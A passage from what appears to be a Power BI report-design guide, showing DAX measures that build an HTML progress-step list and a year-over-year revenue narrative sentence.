"<ol class='steps'>"
    & "<li class='done'><span class='dot'>✓</span><b>Step one</b><small>Done</small></li>"
    & "<li class='doing'><span class='dot'>2</span><b>Step two</b><small>In progress</small></li>"
    & "<li class='todo'><span class='dot'>3</span><b>Step three</b><small>Not started</small></li>"
    & "</ol>"
```
Drive the class (`done`, `doing` or `todo`) from data whenever it exists. Label anything hard-coded as sample data on the page.

## Narrative that rewrites itself for the selected year
Prefer the built-in Narrative visual (custom or Copilot mode). Use HTML only when exact wording and formatting must be fixed. Build sentences from measures, with `IF` choosing the words:
```dax
VAR __cur = [Total revenue]
VAR __py = CALCULATE ( [Total revenue], 'Date'[Year] = MAX ( 'Date'[Year] ) - 1 )
RETURN "<p>Revenue " & IF ( __cur >= __py, "rose", "fell" ) & " <b>" & FORMAT ( ABS ( __cur - __py ) / 1e6, "$#,0.0" ) & "M</b> to <b>" & FORMAT ( __cur / 1e6, "$#,0.0" ) & "M</b>.</p>"
```
~~~~~

